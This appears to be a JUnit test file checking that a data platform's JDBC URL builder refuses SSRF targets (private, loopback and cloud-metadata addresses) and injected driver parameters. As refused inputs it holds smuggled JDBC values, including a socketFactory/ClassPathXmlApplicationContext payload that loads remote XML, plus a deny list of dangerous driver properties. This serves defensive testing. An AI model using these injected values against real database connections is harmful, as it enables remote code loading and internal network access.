package graal.systems.system.sql;

/*-
 * #%L
 * Graal Platform
 * %%
 * Copyright (C) 2024 GraalSystems
 * SPDX-License-Identifier: Apache-2.0
 * #L%
 */

import graal.systems.core.InternalException;
import graal.systems.system.*;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;

import java.util.List;
import java.util.function.Supplier;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

/**
 * Revue sécurité du 2026-10-02, point (3) : l'URL JDBC d'un entrepôt EXTERNE est construite à partir
 * de champs de l'utilisateur et graal-api s'y connecte lui-même — injection de paramètres de pilote
 * (socketFactory, chargement de fichiers locaux…) et SSRF vers le réseau du cluster.
 */
class ExternalJdbcTest {

    private static final String PUBLIC_IP = "203.0.113.7";

    /** Tout nom résout vers une adresse publique : les tests Snowflake ne dépendent pas du DNS du poste. */
    private static final ExternalJdbc.Resolver PUBLIC = name -> new java.net.InetAddress[]{java.net.InetAddress.getByName(PUBLIC_IP)};

    private static <T extends ExternalDataWarehouseOptions> T options(Supplier<T> type, String host, Integer port, String database, String schema) {
        T o = type.get();
        o.setHost(host);
        o.setPort(port);
        o.setDatabase(database);
        o.setSchema(schema);
        return o;
    }

    private static void assertRefused(ExternalDataWarehouseOptions o, String why) {
        assertThatThrownBy(() -> ExternalJdbc.url(o))
                .as(why)
                .isInstanceOf(InternalException.class)
                .satisfies(e -> assertThat(((InternalException) e).getError().getCode()).isEqualTo("DATAWAREHOUSE_INVALID"));
    }

    @Test
    @DisplayName("REFUS SSRF : adresses privées, loopback, link-local, ULA, 0.0.0.0 et noms internes du cluster")
    void privateAndClusterHostsAreRefused() {
        for (String host : List.of("10.0.0.5", "10.42.0.12", "172.16.0.1", "172.31.255.254", "192.168.1.10",
                "127.0.0.1", "127.1.2.3", "::1", "[::1]", "169.254.169.254", "fe80::1", "fc00::1", "fd12:3456::1",
                "0.0.0.0", "::", "::ffff:10.0.0.1", "localhost", "LOCALHOST", "db.localhost",
                "kubernetes.default.svc", "postgres.graal.svc", "postgres.graal.svc.cluster.local", "x.cluster.local",
                "localhost.", "")) {
            assertRefused(options(PostgreSQLOptions::new, host, 5432, "graal", null), host);
        }
        assertRefused(options(PostgreSQLOptions::new, null, 5432, "graal", null), "hôte absent");
    }

    @Test
    @DisplayName("REFUS INJECTION : ni ?, &, ;, /, = ni : dans l'hôte, la base ou le schéma ; port 1..65535")
    void injectedParametersAreRefused() {
        assertRefused(options(PostgreSQLOptions::new, PUBLIC_IP, 5432, "graal?socketFactory=org.springframework.context.support.ClassPathXmlApplicationContext&socketFactoryArg=http://x/a.xml", null), "base ?");
        assertRefused(options(PostgreSQLOptions::new, PUBLIC_IP, 5432, "graal", "public&loggerFile=/tmp/x"), "schéma &");
        assertRefused(options(PostgreSQLOptions::new, PUBLIC_IP + "/x?sslfactory=a", 5432, "graal", null), "hôte / ?");
        assertRefused(options(PostgreSQLOptions::new, PUBLIC_IP + ":1@evil", 5432, "graal", null), "hôte : @");
        assertRefused(options(PostgreSQLOptions::new, "a.example.com,10.0.0.5", 5432, "graal", null), "multi-hôte");
        assertRefused(options(SynapseOptions::new, PUBLIC_IP, 1433, "db;trustServerCertificate=true", null), "base ;");
        SnowflakeOptions sf = options(SnowflakeOptions::new, null, 443, "db", "s&authenticator=externalbrowser");
        sf.setAccount("acme-prod");
        assertThatThrownBy(() -> ExternalJdbc.url(sf, PUBLIC)).as("schéma snowflake &").isInstanceOf(InternalException.class);
        assertRefused(options(MySQLOptions::new, PUBLIC_IP, 3306, "db?allowLoadLocalInfile=true", null), "base mysql ?");
        assertRefused(options(PostgreSQLOptions::new, PUBLIC_IP, 5432, "a=b", null), "base =");
        assertRefused(options(PostgreSQLOptions::new, PUBLIC_IP, 5432, "", null), "base vide");
        for (Integer port : new Integer[]{null, 0, -1, 65536}) {
            assertRefused(options(PostgreSQLOptions::new, PUBLIC_IP, port, "graal", null), "port " + port);
        }
    }

    @Test
    @DisplayName("un hôte public et des noms sains donnent une URL SANS paramètre")
    void cleanUrls() {
        assertThat(ExternalJdbc.url(options(PostgreSQLOptions::new, PUBLIC_IP, 5432, "graal", "public")))
                .isEqualTo("jdbc:postgresql://203.0.113.7:5432/graal");
        assertThat(ExternalJdbc.url(options(SynapseOptions::new, PUBLIC_IP, 1433, "dw", null)))
                .isEqualTo("jdbc:sqlserver://203.0.113.7:1433");
        SnowflakeOptions sf = options(SnowflakeOptions::new, null, null, "DB", "S");
        sf.setAccount("acme-prod");
        assertThat(ExternalJdbc.url(sf, PUBLIC)).as("hôte déduit du compte, port 443 par défaut")
                .isEqualTo("jdbc:snowflake://acme-prod.snowflakecomputing.com:443/");
        assertThat(ExternalJdbc.url(options(DB2Options::new, PUBLIC_IP, 50000, "BLUDB", "APP")))
                .isEqualTo("jdbc:db2://203.0.113.7:50000/BLUDB");
        // Lot L07 : MySQL passe par le pilote MariaDB (ADR 0070), Oracle par EZConnect.
        assertThat(ExternalJdbc.url(options(MySQLOptions::new, "2001:db8::10", 3306, "db", null)))
                .isEqualTo("jdbc:mariadb://[2001:db8::10]:3306/db");
        assertThat(ExternalJdbc.url(options(SqlServerOptions::new, PUBLIC_IP, 1433, "master", "dbo")))
                .isEqualTo("jdbc:sqlserver://203.0.113.7:1433");
        assertThat(ExternalJdbc.url(options(OracleOptions::new, PUBLIC_IP, 1521, "FREEPDB1", null)))
                .isEqualTo("jdbc:oracle:thin:@//203.0.113.7:1521/FREEPDB1");
    }

    @Test
    @DisplayName("lot L07 : ssl_mode fermé (disable|require|verify), traduit par pilote ; Oracle sans TCPS refuse require")
    void sslModes() {
        PostgreSQLOptions pg = options(PostgreSQLOptions::new, PUBLIC_IP, 5432, "graal", null);
        pg.setSslMode("verify");
        assertThat(ExternalJdbc.properties(pg, "u", "p").getProperty("sslmode")).isEqualTo("verify-full");
        SqlServerOptions ms = options(SqlServerOptions::new, PUBLIC_IP, 1433, "master", null);
        assertThat(ExternalJdbc.properties(ms, "u", "p").getProperty("trustServerCertificate")).as("défaut vérifié").isEqualTo("false");
        ms.setSslMode("require");
        assertThat(ExternalJdbc.properties(ms, "u", "p").getProperty("trustServerCertificate")).isEqualTo("true");
        MySQLOptions my = options(MySQLOptions::new, PUBLIC_IP, 3306, "db", null);
        assertThat(ExternalJdbc.properties(my, "u", "p").getProperty("allowPublicKeyRetrieval")).isEqualTo("false");
        my.setSslMode("disable");
        assertThat(ExternalJdbc.properties(my, "u", "p").getProperty("allowPublicKeyRetrieval")).isEqualTo("true");
        my.setSslMode("plaintext");
        assertThatThrownBy(() -> ExternalJdbc.properties(my, "u", "p")).isInstanceOf(InternalException.class);
        OracleOptions ora = options(OracleOptions::new, PUBLIC_IP, 1521, "FREEPDB1", null);
        ora.setSslMode("require");
        assertThatThrownBy(() -> ExternalJdbc.url(ora)).isInstanceOf(InternalException.class);
    }

    @Test
    @DisplayName("lot L07 : l'exception de l'exploitant ouvre une plage privée, jamais la boucle locale ni le lien local")
    void operatorExceptionsAreBounded() throws Exception {
        graal.systems.core.net.DestinationPolicy policy = graal.systems.core.net.DestinationPolicy.of("10.20.0.0/16, 127.0.0.0/8, 169.254.0.0/16");
        java.net.InetAddress inside = java.net.InetAddress.getByName("10.20.3.4");
        java.net.InetAddress outside = java.net.InetAddress.getByName("10.21.3.4");
        assertThat(policy.check("db.corp", name -> new java.net.InetAddress[]{inside})).isEqualTo("db.corp");
        assertThatThrownBy(() -> policy.check("db.corp", name -> new java.net.InetAddress[]{outside}))
                .isInstanceOf(graal.systems.core.net.DestinationPolicy.RefusedDestinationException.class);
        assertThatThrownBy(() -> policy.check("db.corp", name -> new java.net.InetAddress[]{java.net.InetAddress.getByName("127.0.0.1")}))
                .as("boucle locale, même listée").isInstanceOf(graal.systems.core.net.DestinationPolicy.RefusedDestinationException.class);
        assertThatThrownBy(() -> policy.check("db.corp", name -> new java.net.InetAddress[]{java.net.InetAddress.getByName("169.254.169.254")}))
                .as("métadonnées du nuage, même listées").isInstanceOf(graal.systems.core.net.DestinationPolicy.RefusedDestinationException.class);
        assertThatThrownBy(() -> graal.systems.core.net.DestinationPolicy.of("10.0.0.0/4"))
                .as("plage trop large").isInstanceOf(IllegalArgumentException.class);
    }

    @Test
    @DisplayName("dette 47 : NAT64, 6to4 et Teredo refusés ; une IPv6 publique ordinaire acceptée")
    void ipv6TransitionPrefixesAreRefused() throws Exception {
        for (String a : new String[]{"64:ff9b::a00:1", "64:ff9b::808:808", "64:ff9b:1::1", "2002:a00:1::1", "2002:808:808::1", "2001:0:4136:e378::1"}) {
            assertThat(ExternalJdbc.isForbidden(java.net.InetAddress.getByName(a))).as(a).isTrue();
        }
        assertThat(ExternalJdbc.isForbidden(java.net.InetAddress.getByName("2606:4700:4700::1111"))).isFalse();
        assertThat(ExternalJdbc.isForbidden(java.net.InetAddress.getByName("2001:db9::1"))).as("2001:db9 n'est pas Teredo").isFalse();
    }

    @Test
    @DisplayName("REFUS DNS : un nom public qui résout vers UNE adresse interdite est refusé")
    void resolutionToAForbiddenAddressIsRefused() throws Exception {
        java.net.InetAddress pub = java.net.InetAddress.getByName(PUBLIC_IP);
        java.net.InetAddress internal = java.net.InetAddress.getByName("10.43.0.10");
        ExternalJdbc.Resolver rebinding = name -> new java.net.InetAddress[]{pub, internal};
        PostgreSQLOptions o = options(PostgreSQLOptions::new, "db.example.com", 5432, "graal", null);
        assertThatThrownBy(() -> ExternalJdbc.url(o, rebinding))
                .isInstanceOf(InternalException.class)
                .satisfies(e -> assertThat(((InternalException) e).getError().getCode()).isEqualTo("DATAWAREHOUSE_INVALID"));
        ExternalJdbc.Resolver unknown = name -> {
            throw new java.net.UnknownHostException(name);
        };
        assertThatThrownBy(() -> ExternalJdbc.url(o, unknown)).isInstanceOf(InternalException.class);
        assertThat(ExternalJdbc.url(o, name -> new java.net.InetAddress[]{pub}))
                .isEqualTo("jdbc:postgresql://db.example.com:5432/graal");
    }

    @Test
    @DisplayName("base GÉRÉE (ADR 0100, suite du lot 1) : certificat épinglé, verify-full contre lui seul, quel que soit ssl_mode ; ailleurs refusé")
    void aManagedDatabaseIsPinned() throws Exception {
        String pem = graal.systems.system.scheduler.k8s.SelfSignedCertificate.generate(List.of("dw-x.ns.svc"), java.time.Instant.now()).certificatePem();
        var pgOptions = options(PostgreSQLOptions::new, "dw-x.ns.svc", 5432, "graal", null);
        pgOptions.setSslMode("disable");
        var pg = ExternalJdbc.pinned(ExternalJdbc.properties(pgOptions, "graal_ro", "p"), pgOptions, pem);
        assertThat(pg.getProperty("sslmode")).isEqualTo("verify-full");
        java.nio.file.Path file = java.nio.file.Path.of(pg.getProperty("sslrootcert"));
        assertThat(java.nio.file.Files.readString(file)).isEqualTo(pem);

        for (Supplier<? extends ExternalDataWarehouseOptions> type : List.<Supplier<? extends ExternalDataWarehouseOptions>>of(MySQLOptions::new, MariaDBOptions::new)) {
            var o = options(type, "dw-x.ns.svc", 3306, "graal", null);
            var p = ExternalJdbc.pinned(ExternalJdbc.properties(o, "graal_ro", "p"), o, pem);
            assertThat(p.getProperty("sslMode")).isEqualTo("verify-full");
            assertThat(java.nio.file.Files.readString(java.nio.file.Path.of(p.getProperty("serverSslCert")))).isEqualTo(pem);
            assertThat(p.getProperty("allowPublicKeyRetrieval")).isEqualTo("false");
        }

        // Sans certificat : la règle de l'entrepôt externe, rien d'ajouté (sslrootcert reste retiré).
        var plain = ExternalJdbc.pinned(ExternalJdbc.properties(pgOptions, "u", "p"), pgOptions, null);
        assertThat(plain.getProperty("sslrootcert")).isNull();
        assertThat(plain.getProperty("sslmode")).isEqualTo("disable");
        // Un autre moteur n'a pas de certificat posé par graal : refusé, jamais ignoré.
        var sqlserver = options(SqlServerOptions::new, PUBLIC_IP, 1433, "dw", null);
        assertThatThrownBy(() -> ExternalJdbc.pinned(ExternalJdbc.properties(sqlserver, "u", "p"), sqlserver, pem))
                .isInstanceOf(InternalException.class);
    }

    @Test
    @DisplayName("les options passent par Properties ; les propriétés dangereuses des pilotes sont neutres")
    void driverPropertiesAreNeutral() {
        var pg = ExternalJdbc.properties(options(PostgreSQLOptions::new, PUBLIC_IP, 5432, "graal", "public"), "u", "p");
        assertThat(pg.getProperty("user")).isEqualTo("u");
        assertThat(pg.getProperty("password")).isEqualTo("p");
        assertThat(pg.getProperty("currentSchema")).isEqualTo("public");
        for (String k : List.of("socketFactory", "socketFactoryArg", "sslfactory", "sslfactoryarg", "sslhostnameverifier",
                "sslpasswordcallback", "authenticationPluginClassName", "loggerFile", "loggerLevel")) {
            assertThat(pg.getProperty(k)).as(k).isNull();
        }

        // MySQL passe par le pilote MariaDB (ADR 0070) : ses noms de propriétés.
        var mysql = ExternalJdbc.properties(options(MySQLOptions::new, PUBLIC_IP, 3306, "db", null), "u", null);
        assertThat(mysql.getProperty("password")).isNull();
        assertThat(mysql.getProperty("allowLocalInfile")).isEqualTo("false");
        assertThat(mysql.getProperty("allowMultiQueries")).isEqualTo("false");
        assertThat(mysql.getProperty("socketFactory")).isNull();
        assertThat(mysql.getProperty("queryInterceptors")).isNull();

        var mariadb = ExternalJdbc.properties(options(MariaDBOptions::new, PUBLIC_IP, 3306, "db", null), "u", "p");
        assertThat(mariadb.getProperty("allowLocalInfile")).isEqualTo("false");

        var synapse = ExternalJdbc.properties(options(SynapseOptions::new, PUBLIC_IP, 1433, "dw", null), "u", "p");
        assertThat(synapse.getProperty("databaseName")).isEqualTo("dw");
        assertThat(synapse.getProperty("encrypt")).isEqualTo("true");
        assertThat(synapse.getProperty("trustServerCertificate")).isEqualTo("false");
        assertThat(synapse.getProperty("socketFactoryClass")).isNull();
        assertThat(synapse.getProperty("trustManagerClass")).isNull();

        SnowflakeOptions sfo = options(SnowflakeOptions::new, null, 443, "DB", "S");
        sfo.setAccount("acme-prod");
        var snowflake = ExternalJdbc.properties(sfo, "u", "p");
        assertThat(snowflake.getProperty("db")).isEqualTo("DB");
        assertThat(snowflake.getProperty("schema")).isEqualTo("S");
        assertThat(snowflake.getProperty("disableOCSPChecks")).isEqualTo("false");
        assertThat(snowflake.getProperty("enablePutGet")).isEqualTo("false");
    }

    @Test
    @DisplayName("un échec de connexion rend DATAWAREHOUSE_UNAVAILABLE sans le message du pilote")
    void connectionFailureDoesNotLeakTheDriverMessage() {
        PostgreSQLOptions o = options(PostgreSQLOptions::new, PUBLIC_IP, 5432, "graal", null);
        ExternalJdbc.Connector failing = (url, props) -> {
            throw new java.sql.SQLException("FATAL: no pg_hba.conf entry for host \"10.42.0.7\", user \"u\", secret-ish detail", "28000");
        };
        assertThatThrownBy(() -> ExternalJdbc.connect("dw-1", o, "u", "p", name -> new java.net.InetAddress[]{java.net.InetAddress.getByName(PUBLIC_IP)}, failing))
                .isInstanceOf(InternalException.class)
                .satisfies(e -> {
                    InternalException ie = (InternalException) e;
                    assertThat(ie.getError().getCode()).isEqualTo("DATAWAREHOUSE_UNAVAILABLE");
                    assertThat(ie.getMessage()).doesNotContain("pg_hba", "10.42.0.7", "secret-ish");
                    assertThat(ie.getError().getMessage()).doesNotContain("pg_hba", "10.42.0.7", "secret-ish");
                });
    }
}
